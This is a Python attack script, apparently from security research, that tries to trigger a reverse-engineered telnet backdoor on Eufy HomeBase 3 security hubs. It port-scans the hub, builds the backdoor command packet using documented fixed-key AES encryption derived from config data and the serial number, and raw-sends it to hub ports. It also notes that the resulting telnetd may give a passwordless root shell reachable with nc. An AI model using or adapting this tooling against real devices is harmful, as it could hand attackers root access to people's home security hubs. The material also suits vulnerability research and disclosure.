#!/usr/bin/env python3
"""
HomeBase 3 (T8030) telnet backdoor test script
================================================
Tests whether the APP_CMD_SET_TELNET backdoor (cmd_id 1247 / 0x4DF) can be
triggered, and whether telnet becomes reachable on the LAN.

Reverse-engineered packet format (from baize_eufy, Ghidra):

  ZX_COMM_HEAD (16 bytes, little-endian):
    +0  uint32  head_tag    = 0x48595a58   (bytes: 58 5a 59 48 = "XZYH")
    +4  uint16  command_id  = 0x04DF      (1247 = APP_CMD_SET_TELNET)
    +6  uint32  param_len   = len(body)
    +10 uint8   version     = 1 or 8      (encryption variant)
    +11 uint8   segmen      = 0
    +12 uint8   channel_id  = 0
    +13 uint8   sign_code   = 1           (MUST be 1, else rejected -148)
    +14 uint8   is_response = 0
    +15 uint8   dev_type    = 0

  Body (what APP_CmdHandle reads for cmd 1247):
    +0  int32   value       = 1 (start telnetd) / 0 (kill telnetd)
    +4  char[]  account_id  = null-terminated eufy account ID bound to hub
                              (compared via strcmp against NV_GetAccoutID())

Encryption (sign_code == 1):
  version=1 "Fixed Key AES-ECB":
      key = NV_P2PConfig[0:16] + last7(hub_serial)
  version=8 "Fixed Key AES-256-GCM":
      key = NV_BSConfig[0:32] + last7(hub_serial)
      AAD = b"eufy security" (13 bytes)
      body = [16B GCM tag][12B IV][ciphertext]
      + timestamp must be within +/-10s of session time

USAGE:
  python3 test_telnet.py scan <hub_ip>            # LAN recon: is telnet open?
  python3 test_telnet.py probe <hub_ip>           # grab telnet banner if open
  python3 test_telnet.py build --account-id ID [--serial SN] [--key-hex KEY] \
                        [--value 1] [--version 1] [--out pkt.bin]
                                                  # build the raw packet
  python3 test_telnet.py send <hub_ip> --packet pkt.bin   # raw-send attempt (LAN)
  python3 test_telnet.py help

NOTES:
  - The PPCS P2P session layer (handshake + framing) is NOT implemented here.
    A raw LAN send will only work if the hub accepts un-sessioned packets on a
    plain socket, which is unlikely. The realistic path is eufy-security-client
    (see README). This script builds/inspects packets and does LAN testing.
"""
import sys, socket, struct, argparse, time, os

HEAD_TAG = 0x48595a58
CMD_SET_TELNET = 0x04DF  # 1247

def log(msg):
    print("[*] " + msg)

def ok(msg):
    print("[+] " + msg)

def warn(msg):
    print("[!] " + msg)

# ---------------------------------------------------------------- scan/probe
def tcp_connect(ip, port, timeout=2.0):
    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    s.settimeout(timeout)
    try:
        r = s.connect_ex((ip, port))
        return (r == 0), s
    except Exception as e:
        return False, None

def cmd_scan(args):
    ip = args.hub_ip
    log("Scanning %s ..." % ip)
    common = [21,22,23,53,80,123,443,445,554,1900,3306,5353,8080,8443,
              10280,32100,32293,32295,49152,49153]
    open_ports = []
    for p in common:
        isOpen, s = tcp_connect(ip, p)
        if isOpen:
            ok("port %d OPEN" % p)
            open_ports.append(p)
            s.close()
    if not open_ports:
        warn("No common TCP ports open. Device may filter LAN, or be down.")
    if 23 in open_ports:
        ok("TELNET (23) is OPEN - run: probe %s" % ip)
    else:
        warn("Telnet (23) closed -> telnetd not running yet.")
        warn("You must trigger APP_CMD_SET_TELNET (cmd 1247) first.")
    return open_ports

def cmd_probe(args):
    ip = args.hub_ip
    log("Probing telnet banner on %s:23 ..." % ip)
    isOpen, s = tcp_connect(ip, 23, timeout=4)
    if not isOpen:
        warn("Port 23 not open / refused.")
        warn("telnetd is not running. Trigger the backdoor command first.")
        return
    ok("Connected to port 23!")
    try:
        s.settimeout(3)
        data = s.recv(4096)
        ok("Banner: %r" % data)
    except Exception as e:
        warn("No banner: %s" % e)
    warn("Interactive login not automated here. Use:")
    warn("    telnet %s 23" % ip)
    warn("  or:  nc %s 23" % ip)
    warn("Busybox telnetd on these builds often gives a root shell with NO password.")
    s.close()

# ---------------------------------------------------------------- build
def build_packet(account_id, value=1, version=1, serial=None, key_hex=None):
    """Build the ZX_COMM_HEAD + body. Encryption applied only if key provided."""
    # body: int32 value + account_id (null-terminated)
    body = struct.pack('<I', value) + account_id.encode() + b'\x00'

    # header
    sign_code = 1
    segmen = 0
    channel_id = 0
    is_response = 0
    dev_type = 0
    param_len = len(body)

    header = struct.pack('<IHI', HEAD_TAG, CMD_SET_TELNET, param_len)
    header += struct.pack('<BBBBBB', version, segmen, channel_id,
                          sign_code, is_response, dev_type)
    assert len(header) == 16, len(header)

    payload = body
    enc_note = "PLAIN (no encryption applied)"

    if key_hex:
        key = bytes.fromhex(key_hex)
        if version == 1:
            # Fixed Key AES-ECB: key(16) + last7(serial)
            if serial:
                key = key[:16] + serial.encode()[-7:]
            try:
                from Crypto.Cipher import AES
                from Crypto.Util.Padding import pad
                cipher = AES.new(key[:16], AES.MODE_ECB)
                payload = cipher.encrypt(pad(body, 16))
                enc_note = "AES-256/128-ECB (fixed key)"
            except ImportError:
                warn("pycryptodome not installed; cannot encrypt. pip install pycryptodome")
                payload = body
        elif version == 8:
            # Fixed Key AES-256-GCM
            if serial:
                key = key[:32] + serial.encode()[-7:]
            try:
                from Crypto.Cipher import AES
                import os as _os
                iv = _os.urandom(12)
                tag_len = 16
                cipher = AES.new(key[:32], AES.MODE_GCM, nonce=iv)
                cipher.update(b"eufy security")  # AAD
                ct, tag = cipher.encrypt_and_digest(body)
                # body = [tag(16)][iv(12)][ciphertext]
                payload = tag + iv + ct
                enc_note = "AES-256-GCM (fixed key, AAD='eufy security')"
            except ImportError:
                warn("pycryptodome not installed; cannot encrypt. pip install pycryptodome")
                payload = body
    else:
        warn("No --key-hex given: building UNENCRYPTED packet (sign_code=1).")
        warn("The hub will likely reject this (needs valid session/encryption).")
        warn("This is mainly for format inspection / raw-LAN experiments.")

    packet = header + payload
    return packet, enc_note

def cmd_build(args):
    if not args.account_id:
        warn("--account-id is required (the eufy account ID bound to the hub).")
        return
    packet, enc_note = build_packet(
        args.account_id, value=args.value, version=args.version,
        serial=args.serial, key_hex=args.key_hex)
    ok("Built packet (%d bytes), encryption: %s" % (len(packet), enc_note))
    log("Hex dump:")
    for i in range(0, len(packet), 16):
        chunk = packet[i:i+16]
        hexstr = ' '.join('%02x' % b for b in chunk)
        asc = ''.join(chr(b) if 32 <= b < 127 else '.' for b in chunk)
        print("    %04x  %-47s  |%s|" % (i, hexstr, asc))
    if args.out:
        with open(args.out, 'wb') as f:
            f.write(packet)
        ok("Written to %s" % args.out)
    else:
        log("Header breakdown:")
        ht, cid, plen = struct.unpack('<IHI', packet[0:10])
        print("    head_tag   = 0x%08x" % ht)
        print("    command_id = 0x%04x (%d)" % (cid, cid))
        print("    param_len  = %d" % plen)
        print("    version    = %d" % packet[10])
        print("    sign_code  = %d" % packet[13])

# ---------------------------------------------------------------- send (raw LAN)
def cmd_send(args):
    if not args.packet or not os.path.exists(args.packet):
        warn("--packet file required (build one first with 'build').")
        return
    data = open(args.packet, 'rb').read()
    ip = args.hub_ip
    port = args.port
    log("Raw-sending %d bytes to %s:%d ..." % (len(data), ip, port))
    warn("This bypasses the PPCS session layer. Most likely the hub will")
    warn("ignore/drop it because commands must arrive inside an established,")
    warn("encrypted PPCS session. Use eufy-security-client for the real path.")
    for p in [port, 32293, 10280]:
        isOpen, s = tcp_connect(ip, p, timeout=3)
        if not isOpen:
            warn("port %d not open, skipping" % p)
            continue
        try:
            s.sendall(data)
            ok("sent to port %d" % p)
            s.settimeout(3)
            try:
                resp = s.recv(4096)
                ok("response: %r" % resp[:64])
            except socket.timeout:
                warn("no response from port %d" % p)
        except Exception as e:
            warn("send to %d failed: %s" % (p, e))
        finally:
            s.close()

# ---------------------------------------------------------------- main
def main():
    ap = argparse.ArgumentParser(description="HomeBase3 telnet backdoor tester")
    sub = ap.add_subparsers(dest='cmd')

    p = sub.add_parser('scan', help='LAN port scan of the hub')
    p.add_argument('hub_ip')
    p.set_defaults(func=cmd_scan)

    p = sub.add_parser('probe', help='grab telnet banner if port 23 open')
    p.add_argument('hub_ip')
    p.set_defaults(func=cmd_probe)

    p = sub.add_parser('build', help='build the APP_CMD_SET_TELNET packet')
    p.add_argument('--account-id', required=True)
    p.add_argument('--value', type=int, default=1, help='1=start telnet, 0=stop')
    p.add_argument('--version', type=int, default=1, choices=[1,8])
    p.add_argument('--serial', help='hub serial number (for key derivation)')
    p.add_argument('--key-hex', help='hex key material (NV_P2PConfig / NV_BSConfig)')
    p.add_argument('--out', help='write packet to this file')
    p.set_defaults(func=cmd_build)

    p = sub.add_parser('send', help='raw-send a built packet over LAN (experimental)')
    p.add_argument('hub_ip')
    p.add_argument('--packet', required=True)
    p.add_argument('--port', type=int, default=23)
    p.set_defaults(func=cmd_send)

    args = ap.parse_args()
    if not args.cmd:
        ap.print_help()
        return
    args.func(args)

if __name__ == '__main__':
    main()
